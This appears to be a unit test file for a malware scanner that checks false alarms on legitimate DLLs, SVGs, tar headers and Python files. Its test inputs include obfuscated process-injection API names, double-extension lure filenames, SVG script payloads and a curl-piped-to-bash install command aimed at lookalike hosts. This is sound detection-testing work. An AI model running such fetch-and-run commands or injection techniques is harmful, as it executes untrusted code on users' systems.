# SPDX-License-Identifier: GPL-3.0-or-later
# Copyright (C) 2026 Riza Karlsen
"""False alarms found by rating 79,000 libraries, Python files, pages and archives of an ordinary PC: Git's library for Unix programs,
Chromium's start library, NVIDIA's CUDA, Unity's window library, and texts that only look like something else. Each with the
harmful file that looks like it. All samples are made here and only read."""
import struct
import unittest

from tests import _env  # noqa: F401
import engine as E
import yararules
from tests.test_deep_programs import version
from tests.test_fp_fixes import pe, scan

P = lambda x: x.replace('~~', '')  # noqa: E731
INJECTS = ['WriteProcess~~Memory', 'CreateRemote~~Thread', 'VirtualAlloc~~Ex', 'OpenProcess']
INJECTS = [P(x) for x in INJECTS]
CAN = 'can write code into other running programs'
UNIX = [b'cygwin_internal', b'cygwin_conv_path', b'cygwin_split_path', b'fork', b'vfork'] + [b'fn%d' % i for i in range(1600)]
ELF = sorted(E._CHROME_ELF)


def points(r, start):
    return [x[0] for x in r['reasons'] if x[1].startswith(start)]


def library(offers, takes='user32.dll', **about):
    """A harmless DLL that offers functions of these names, imports from one library, and says who made it."""
    b = bytearray(pe(INJECTS))
    b = b.replace(b'user32.dll\0', takes.encode().ljust(10, b'\0')[:10] + b'\0')
    names, table = b'', b''
    base = 0x4000 + 40 + 4 * len(offers)
    for n in offers:
        table += struct.pack('<I', base + len(names))
        names += n + b'\0'
    body = struct.pack('<IIIIIIIIII', 0, 0, 0, 0, 1, len(offers), len(offers), 0, 0x4000 + 40, 0) + table + names
    body += bytes(-len(body) % 8)
    ver = len(body)
    if about:
        v = version(**about)
        body += struct.pack('<12xHHII', 0, 1, 16, 0x80000018) + struct.pack('<12xHHII', 0, 1, 1, 0x80000030)
        body += struct.pack('<12xHHII', 0, 1, 0x409, 0x48) + struct.pack('<IIII', 0x4000 + ver + 0x58, len(v), 0, 0) + v
    body += bytes(-len(body) % 0x200)
    i = b.find(b'.edata')
    struct.pack_into('<8sIIII', b, i, b'.edata', len(body), 0x4000, len(body), 0x2600)
    struct.pack_into('<II', b, 0x80 + 24 + 96, 0x4000 if offers else 0, 40)
    if about:
        struct.pack_into('<II', b, 0x80 + 24 + 96 + 16, 0x4000 + ver, len(body) - ver)
    return bytes(b[:0x2600]) + body


class Known(unittest.TestCase):
    def test_known_library(self):
        two = 2 << 20
        self.assertTrue(E.known_library(UNIX, ['kernel32.dll'], two))
        self.assertTrue(E.known_library(ELF, ['KERNEL32.dll', 'ntdll.dll'], 9))
        self.assertTrue(E.known_library([b'PyInit_win32process'], ['kernel32.dll', 'pywintypes312.dll'], 9))
        for how, a in {'few functions': (UNIX[:900], [], two), 'a small file': (UNIX, [], 9000), 'without fork': (UNIX[:3] + UNIX[5:], [], two),
                       'reaches the internet': (ELF, ['kernel32.dll', 'ws2_32.dll'], 9), 'half of them': (ELF[:9], ['kernel32.dll'], 9),
                       'python, internet': ([b'PyInit_win32process'], ['pywintypes312.dll', 'wininet.dll'], 9), 'python, alone': ([b'PyInit_win32process'], ['kernel32.dll'], 9),
                       'another module': ([b'PyInit_tool'], ['pywintypes312.dll'], 9), 'nothing': ([], [], two)}.items():
            with self.subTest(how):
                self.assertEqual(E.known_library(*a), '')

    def test_in_a_program(self):
        self.assertEqual(points(scan('chrome_elf.dll', library(ELF, 'ntdll.dll')), CAN), [10])
        self.assertEqual(points(scan('chrome_elf.dll', library(ELF[:5], 'ntdll.dll')), CAN), [20])
        self.assertEqual(points(scan('chrome_elf.dll', library(ELF, 'ws2_32.dll')), CAN), [20])

    def test_names_with_another_number(self):
        for a, b in (('glfw3.dll', 'glfw.dll'), ('sdl_ttf.dll', 'sdl2_ttf.dll')):
            self.assertTrue(E.other_version(a, b))
        for a, b in (('glfw3.dll', 'glew.dll'), ('a1.dll', 'a2b.dll'), ('tool1.exe', 'tool.exe'), ('1234567.dll', '89.dll')):
            self.assertFalse(E.other_version(a, b), (a, b))


class Makers(unittest.TestCase):
    CUDA = [b'curand_%d' % i for i in range(27)] + [b'NvOptimusEnablement']
    SAYS = {'CompanyName': 'NVIDIA Corporation', 'ProductName': 'NVIDIA CUDA RAND Library'}

    @staticmethod
    def unsigned(data, name):
        r = scan(name, data)
        E.apply_signature(r, 'NotSigned', '', '')
        return sum(points(r, 'claims to be made by') + points(r, 'says it is made by')), sum(points(r, 'is a build of'))

    def test_cuda(self):
        self.assertEqual(self.unsigned(library(self.CUDA, **self.SAYS), 'curand64_10.dll'), (0, 4))
        for how, b in {'other functions': library([b'run%d' % i for i in range(30)], **self.SAYS), 'too few': library(self.CUDA[:9], **self.SAYS), 'none': library([], **self.SAYS),
                       'another product': library(self.CUDA, CompanyName='NVIDIA Corporation', ProductName='NVIDIA Driver'),
                       'reaches the internet': library(self.CUDA, 'ws2_32.dll', **self.SAYS)}.items():
            with self.subTest(how):
                claim, build = self.unsigned(b, 'curand64_10.dll')
                self.assertGreaterEqual(claim, 10)
                self.assertEqual(build, 0)

    def test_what_visual_studio_fills_in(self):
        def rate(**more):
            r = E.new_result('UnityEngine.UI.dll')
            r.update({'kind': 'pe', 'company': 'Microsoft', 'filled_in': True, **more})
            E.apply_signature(r, 'NotSigned', '', '')
            return sum(p for p, t, h in r['reasons'])
        self.assertEqual(rate(), 8)
        self.assertGreaterEqual(rate(filled_in=False), 15)

    def test_when_it_is_filled_in(self):
        """Only for a .NET library, only this word, and only when nothing else in it speaks of Microsoft."""
        r = scan('a.dll', library([b'a'], CompanyName='Microsoft', ProductName='guisystem'))
        self.assertFalse(r['filled_in'])                                # (no .NET library)


class Texts(unittest.TestCase):
    def rule(self, text):
        return [x['rule'] for x in yararules.scan(b'MZ' + bytes(200) + text.encode() + bytes(20), 'a.exe', {}) if x['rule'].startswith('Double_Ext')]

    def test_a_name_that_goes_on(self):
        for text in ('n==r.doc.scr' + 'ollTop', 'a.doc.scr' + 'ollLeft=1', 'x.pdf.exe' + 'cute()'):
            with self.subTest(text):
                self.assertEqual(self.rule(text), [])
        for text in ('invoice.pdf.exe', 'photo.JPG.scr" ', 'letter.docx.exe\r\n', 'a.doc.scr'):
            with self.subTest(text):
                self.assertTrue(self.rule(text))

    def test_the_word_of_a_tar_file(self):
        head = bytearray(b'// reads archives\n'.ljust(512, b' '))
        head[257:262] = b'ustar'
        for after, tar in ((b'\0', True), (b' ', True), (b'\\', False), (b"'", False)):
            head[262:263] = after
            with self.subTest(after):
                self.assertEqual(E.tar_header(bytes(head)), tar)

    def test_a_picture_with_nothing_in_its_script(self):
        def svg(x):
            r = E.new_result('a.svg')
            E.analyze_blob(r, 'a.svg', ('<svg xmlns="http://www.w3.org/2000/svg">' + x + '</svg>').encode(), E.new_ctx(), 0)
            return points(r, 'picture (.svg) that contains')
        for x in ('<script xmlns="" />', '<script></script>', '<script type="text/javascript">\n</script>'):
            with self.subTest(x):
                self.assertEqual(svg(x), [])
        for x in ('<script>a()</script>', '<script href="https://example.com/a.js"/>', '<script src="a.js"></script>', '<script/><script>a()</script>',
                  '<script xlink:href="data:,a()" />', '<g onload="a()"/><script/>'):
            with self.subTest(x):
                self.assertEqual(svg(x), [20])

    def test_a_makers_command_in_python(self):
        def rate(address, more=''):
            text = '"""Install: `' + P('cu~~rl -LsSf ') + address + P(' | ba~~sh -s') + more + '`."""\nprint(1)\n'
            r = E.new_result('skills.py')
            E.analyze_blob(r, 'skills.py', text.encode(), E.new_ctx(), 0)
            return sum(p for p, t, h in r['reasons'])
        self.assertLess(rate('https://hf.co/cli/install.sh'), 10)
        for address, more in (('https://hf.co.example.com/cli/install.sh', ''), ('https://example.com/install.sh', ''), ('https://hf.co/someone/files/install.sh', ''),
                              ('https://hf.co/cli/install.sh', ' -- a b')):
            with self.subTest(address, more=more):
                self.assertGreaterEqual(rate(address, more), 20)


if __name__ == '__main__':
    unittest.main()
